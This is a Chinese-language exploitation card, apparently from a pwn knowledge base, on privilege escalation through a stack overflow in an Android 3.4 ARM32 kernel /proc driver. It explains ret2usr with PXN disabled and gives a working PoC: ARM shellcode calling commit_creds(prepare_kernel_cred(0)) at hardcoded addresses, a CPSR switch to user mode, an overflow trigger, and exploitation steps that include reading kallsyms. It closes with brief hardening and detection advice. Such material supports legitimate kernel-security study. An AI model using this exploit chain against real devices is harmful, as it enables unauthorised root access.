---
id: binary-pwn-kernel-android-arm32-proc-write-stack-overflow-ret2usr
title: Android 3.4 内核 /proc write 栈溢出：PXN 未开启下 ret2usr 执行用户态 shellcode，commit_creds 提权后 MSR CPSR 切回用户态拿 root shell
type: scenario
domain: binary
path: binary/pwn/kernel
technique: android-arm32-proc-write-stack-overflow-ret2usr
tags:
- pwn
- kernel
- android
- arm32
- stack-overflow
- ret2usr
- commit-creds
- pxn
- kallsyms
- privilege-escalation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1246
  verified_at: '2026-12-14T12:16:33+08:00'
  notes: 已对照原文全文与全部8张图核对：/proc/stack_buffer_overflow 驱动 copy_from_user 无长度校验、PXN 短描述符位图（图03）、kptr_restrict 前后 kallsyms 输出 0xc0039834/0xc0039d34（图04/05）、72 字节 POC 触发 PC=0x41414140/LR=0x41414141 panic（图06/07）、exp 打印 shellcdoe 0x827c/payload 0x82d5 后 uid=1000→uid=0（图08），均与卡片一致。ret2usr 原理、commit_creds(prepare_kernel_cred(0))、MSR CPSR_c 切用户态、Thumb LSB+1 说明均与原文一致。原文未标注受影响版本区间（3.4 为测试内核），affected_versions 省略正确；无 CVE。5 个关联卡均存在；dedup 最高候选为卡片自身，dup-scan 无涉及本卡的 pair；无 sources 字段，domain=binary 与 path 首段一致，未含赛事名称。未复现。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-android-arm32-proc-write-stack-overflow-ret2usr/
draft: false
kb_aliases:
- Android 内核提权
- PXN 绕过
- ret2usr
- commit_creds prepare_kernel_cred
- MSR CPSR_c 用户态切换
- kptr_restrict
- goldfish 内核栈溢出
- /proc 驱动栈溢出
---

## 一句话结论

Android goldfish 3.4 内核未开启 PXN（ARM 的特权执行禁止位），当可写 `/proc` 驱动的 write 处理函数把用户数据按任意长度 `copy_from_user` 进 64 字节内核栈缓冲区时，普通用户可覆盖返回地址跳到自己 mmap 的 RWX 用户页执行 shellcode：`commit_creds(prepare_kernel_cred(0))` 提权后用 `MSR CPSR_c` 把 CPU 切回用户模式，再调用用户态函数 `execl("/system/bin/sh")`，获得 root shell。

## 原理

- **漏洞形态**：驱动 `create_proc_entry("stack_buffer_overflow", 0666, NULL)` 注册 `/proc/stack_buffer_overflow`，write 回调把 `count` 字节从用户空间拷入 `char buf[64]`，完全未校验长度（`copy_from_user` 相当于内核态 memcpy），可直接覆盖内核栈上保存的返回地址。
- **PXN 与 ret2usr**：PXN（Privileged Execute-Never）是 ARM 页表描述符中的一位（与 XN 并列），置位后禁止内核态执行用户空间代码。3.4 内核默认未开启 PXN（3.10+ 开启），因此内核态可以跳到用户页执行 shellcode——即 ret2usr；PXN 只限制执行用户页，不限制内核读写用户数据。
- **符号地址获取**：`/proc/kallsyms` 保存全部内核符号地址，`/proc/sys/kernel/kptr_restrict=1` 时地址被抹为 0；测试环境（userdebug/adb root）把它置 0 后可直接 `grep commit_creds`/`prepare_kernel_cred` 得到 `0xc0039834`/`0xc0039d34`。真实场景若无此权限，需要先通过信息泄露获得内核基址。
- **溢出偏移**：缓冲区 64 字节，ARM32 保存的 `r11`/`lr` 各 4 字节，因此 72 字节即可覆盖到 PC（exp 中 `pc = buf + 64 + 1*4`，即第 68 字节起写 shellcode 地址）。
- **shellcode 流程**（ARM32）：
  1. `LDR R3, =prepare_kernel_cred; MOV R0, #0; BLX R3` —— 生成 root cred；
  2. `LDR R3, =commit_creds; BLX R3` —— 应用到当前进程；
  3. `mov r3, #0x40000010; MSR CPSR_c, R3` —— 把 CPSR 的 M[4:0] 置为 0b10000（User 模式），从内核态切回用户态（不切换则用户态函数在 SVC 模式执行，行为异常）；
  4. `LDR R3, =payload; BLX R3` —— 跳用户态函数 `payload()`，其 `execl("/system/bin/sh", "sh", NULL)` 得到 root shell。
- **Thumb 细节**：BX 类跳转目标地址 LSB=1 时切 Thumb 模式，IDA 中看到的函数地址需 +1（exp 打印 `shellcode addr: 0x827c`、`payload: 0x82d5`）。

## 触发条件

- 内核中存在对普通用户可写、且把用户数据无长度校验拷入内核栈缓冲区的 `/proc`（或字符设备）入口。
- 内核未启用 PXN/SMEP（3.4 时代 Android/goldfish 默认），或存在其他可执行用户页的原语。
- 能获得内核符号地址：`kptr_restrict=0`、`nokaslr`、符号泄露或已知固件偏移。
- 用户进程可建立 RWX 映射存放 shellcode（无严格 W^X 限制）。

## 利用步骤

1. 确认漏洞入口：向 `/proc/stack_buffer_overflow` 写入超长数据，观察内核 panic 与 PC 被覆盖（`PC is at 0x41414140`，LSB 置位导致 Thumb 位表现）。
2. 关闭地址限制并取符号：`echo 0 > /proc/sys/kernel/kptr_restrict`，`cat /proc/kallsyms | grep -E 'commit_creds|prepare_kernel_cred'`。
3. 编写 exp：把 shellcode 放入可执行映射，构造 `64 字节填充 + 4 字节占位(r11) + shellcode 地址`，write 到 `/proc/stack_buffer_overflow`。
4. shellcode 执行 `commit_creds(prepare_kernel_cred(0))` 后 `MSR CPSR_c` 切回用户态并调用 `payload()`。
5. `id` 确认 uid=0，获得 root shell。

## PoC

```c
#define MAX 64
asm(
    ".text\n.align 2\n.code 32\n.globl shellCode\n"
    "shellCode:\n\t"
    "LDR R3, =0xc0039d34\n\t"   // prepare_kernel_cred
    "MOV R0, #0\n\t"
    "BLX R3\n\t"
    "LDR R3, =0xc0039834\n\t"   // commit_creds
    "BLX R3\n\t"
    "mov r3, #0x40000010\n\t"   // CPSR: User mode
    "MSR CPSR_c, R3\n\t"
    "LDR R3, =0x82d5\n\t"       // payload()，按编译结果填写
    "BLX R3\n\t");

void trigger_vuln(int fd) {
    char buf[MAX + 2 * sizeof(void *)];          // 72 字节
    memset(buf, 'A', sizeof(buf));
    void *pc = buf + MAX + 1 * sizeof(void *);   // 覆盖返回地址
    *(void **)pc = (void *)shellCode;
    write(fd, buf, sizeof(buf));
}
```

```text
# 崩溃验证（POC）：72 字节 A 覆盖 PC
echo AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA > /proc/stack_buffer_overflow
# 内核 panic：PC is at 0x41414140 / LR is at 0x41414141
```

## 变体与关联

- 变体：x86 内核 ret2usr 走低地址 mmap 函数指针，见 [[binary-pwn-kernel-module-mmap-low-address-shellcode-ret2usr]]；SMEP 开启时需内核 ROP 写 CR4 清位，见 [[binary-pwn-kernel-stack-leak-cr4-smep-smap-ret2usr]]。
- 变体：3.10+ 内核开启 PXN 后本链失效，需改用内核 ROP 调 `commit_creds`（不执行用户页），见 [[binary-pwn-kernel-smep-bypass-kernel-rop-commit-creds]]。
- 关联：内核栈溢出基础与 canary/KASLR 场景，见 [[binary-pwn-kernel-core-stack-overflow-rop]]、[[binary-pwn-kernel-hackme-module-stack-overflow-canary-kernel-rop]]。
- 边界：`kptr_restrict=1` 且无泄露、PXN/SMEP 开启、栈 canary、W^X 禁止用户页执行、`/proc` 设备非 0666 时失效。

## 检测与防御

- 加固：内核启用 PXN/SMEP、KASLR、stack canary 与 `kptr_restrict=1`；生产内核禁止加载未签名模块。
- 驱动修复：`copy_from_user` 严格限制长度（`min(count, sizeof(buf))`）并校验返回值；不要创建 0666 的调试 `/proc` 入口。
- 检测：内核 oops 中出现 PC 落在用户地址区间（如 `0x41414140` 或低地址 RWX 映射）；用户进程建立 RWX 映射后写 `/proc` 设备；`/proc/kallsyms` 被改为可读地址。
- 检测（Android）：userdebug 设备限制 adb root；监控 su 1000 进程执行未知 ELF 并触发内核异常。
